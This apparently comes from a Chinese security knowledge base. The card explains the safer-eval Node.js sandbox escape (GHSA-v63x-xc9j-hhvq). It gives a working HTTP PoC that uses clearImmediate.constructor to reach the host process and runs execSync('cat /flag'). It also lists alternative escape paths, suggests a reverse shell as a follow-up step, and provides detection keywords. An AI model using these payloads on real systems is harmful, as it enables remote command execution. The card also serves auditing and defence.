---
id: binary-pwn-sandbox-escape-safer-eval-clearimmediate-constructor-process
title: safer-eval 沙箱库对内置函数过滤不全：clearImmediate.constructor 取宿主 Function 逃逸 vm 拿到 process 执行命令（GHSA-v63x-xc9j-hhvq）
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: node-sandbox-builtin-constructor-escape
tags:
- sandbox-escape
- nodejs
- vm
- safer-eval
- constructor
- function
- npm
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1009
  verified_at: '2026-11-22T22:55:54+08:00'
  notes: 已对照原文全文核对（原文无图）：GHSA-v63x-xc9j-hhvq 链接、safer-eval 对内置函数过滤不全使 clearImmediate.constructor 取到 vm 外对象、POST /eval 的 e 参数、payload 原文逐字一致（IIFE + clearImmediate.constructor("return process;")() + process.mainModule.require("child_process").execSync("cat /flag")）。原文未给 safer-eval 版本号，affected_versions 留空正确；原文未附执行回显截图，卡内 PoC 的“响应返回 /flag 内容”属预期结果，未在原文验证。关联卡均存在。dedup 无同库同链卡（原生 vm 卡/其他库卡均不同），独立保留。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-safer-eval-clearimmediate-constructor-process/
draft: false
kb_aliases:
- safer-eval 沙箱逃逸
- GHSA-v63x-xc9j-hhvq
- clearImmediate.constructor
- Node vm 上下文逃逸
- 内置函数 constructor 逃逸
---

## 一句话结论

应用用 npm 包 `safer-eval` 在 vm 中执行用户表达式时，该库对沙箱上下文的处理没有屏蔽内置函数对象上的 `constructor`：表达式里写 `clearImmediate.constructor("return process;")()` 就能越过 vm 边界取到宿主 `process`，再经 `process.mainModule.require("child_process").execSync(...)` 执行任意系统命令（GHSA-v63x-xc9j-hhvq，原文据此读取 `/flag`）。

## 原理

- **safer-eval 的定位**：它是一个“更安全的 eval”封装，内部用 Node `vm` 模块在新上下文中执行用户字符串，期望连 `process`、`require` 这类宿主能力都不可见；调用方通常只把它当作表达式求值器（原文应用提供 `POST /eval` 的 `e` 参数）。
- **内置函数是宿主对象的入口**：沙箱里能访问的 `clearImmediate`、`setTimeout`、`queueMicrotask` 等是 V8/宿主提供的函数对象，其 `constructor` 属性指向 `Function` 构造器；`constructor("return process;")()` 用 Function 在宿主全局作用域编译并执行代码，返回真实的 `process` 对象——沙箱“没有 process 变量”的限制被绕过。
- **过滤缺口**：safer-eval 受影响的版本没有对内建函数属性链做拦截（GitHub Advisory GHSA-v63x-xc9j-hhvq 记录该逃逸），因此任何能拿到任一内建函数对象的表达式都可以用 `.constructor` 回到宿主上下文。
- **从 process 到命令执行**：`process.mainModule` 指向 CommonJS 主模块，其 `require` 等价于 `Module._load`，可加载 `child_process`；`execSync(cmd).toString()` 同步执行命令并返回输出，若应用把表达式结果回显，即形成稳定的命令回显通道。
- **与原生 vm 逃逸的关系**：本质都是“沙箱能触达宿主 Realm 的对象/构造器”；原生 vm 常用 `this.constructor.constructor`，本处是用库暴露的内建函数作跳板，触发条件和利用面取决于库的过滤实现。

## 触发条件

- 应用把用户可控字符串交给受影响版本的 `safer-eval`（或同样封装不完善的 vm 库）执行，并把结果/异常回显或记录。
- Node 环境为 CommonJS 主模块运行，`process.mainModule.require` 可用（原文利用成功；若不可用可换 `process.binding`/`module._load` 等变体）。
- 依赖清单（`package.json`/lockfile）可被攻击者或审计者获知，用于定位 `safer-eval` 版本并对照 advisory。

## 利用步骤

1. 识别目标是否存在表达式求值接口（如 `POST /eval` 的 `e` 参数），以及后端是否使用 `safer-eval`/vm 封装库；可从报错、依赖泄露、源码审计确认。
2. 用内建函数取宿主 Function：`clearImmediate.constructor("return process;")()`。
3. 拼接命令执行：`process.mainModule.require("child_process").execSync("cat /flag").toString()`，作为表达式返回值（原文 payload 为 IIFE，返回命令输出）。
4. 提交请求，读取回显；将命令换成反弹 shell/写文件等进一步利用。
5. 同法尝试 `setTimeout.constructor`、`queueMicrotask.constructor` 等其它内建函数，确认不是单点过滤。

## PoC

```http
POST /eval HTTP/1.1
Host: target
Content-Type: application/json

{"e":"(function () { const process = clearImmediate.constructor(\"return process;\")(); return process.mainModule.require(\"child_process\").execSync(\"cat /flag\").toString() })()"}
```

```text
# 响应中返回 /flag 内容，证明已逃逸 vm 并执行系统命令
```

## 变体与关联

- 变体：跳板函数换成 `setTimeout`、`setInterval`、`queueMicrotask`、`clearTimeout` 等内建函数；取构造器也可用 `constructor.constructor`、`__lookupGetter__` 等原型链技巧。
- 变体：`process.mainModule` 不可用时，可尝试 `process.binding('spawn_sync')`、`global.process.constructor.constructor('return require')()`、`module.constructor._load('child_process')` 等路径。
- 关联：[[binary-pwn-sandbox-escape-nodejs-vm-constructor-constructor]]（原生 vm 的 `this.constructor.constructor` 逃逸；本卡是库层内建函数跳板）。
- 关联：[[web-nodejs-eval-math-constructor-allowlist-bypass]]（字符白名单场景下用 `Math.constructor.constructor` + fromCharCode 构造 RCE，同属“构造器可达即逃逸”）。
- 关联：[[binary-pwn-sandbox-escape-vm2-promise-species-cve-2023-37466]]（vm2 的 Promise 原型链逃逸；不同库不同原语）。
- 审计要点：在 `package.json`/lockfile 中搜 `safer-eval`、`vm2`、`vm` 封装库版本，对照 advisory；检查表达式接口返回值是否回显。

## 检测与防御

- 防御：升级 `safer-eval` 到修复版本（对照 GHSA-v63x-xc9j-hhvq），或改用进程级隔离（子进程/容器 + seccomp）执行不可信表达式；Node 官方明确 vm 不是安全机制，不要把 vm/vm2/safer-eval 当作安全边界。
- 防御：表达式求值仅支持白名单语法（数字/运算符/受限函数），不要直接 eval 任意 JS；对求值进程降权、限制可访问文件与网络。
- 检测：表达式参数中出现 `constructor`、`clearImmediate`、`process`、`mainModule`、`child_process`、`execSync` 等关键字；`/eval` 类接口的高频调用与异常长输出。
- 检测：Node 进程异常创建子进程（`child_process`）或读取敏感文件；依赖漏洞扫描告警 `safer-eval` 受影响版本。
- 兜底：即使升级库，仍以操作系统级沙箱作为最终隔离，避免单靠 JS 层过滤。
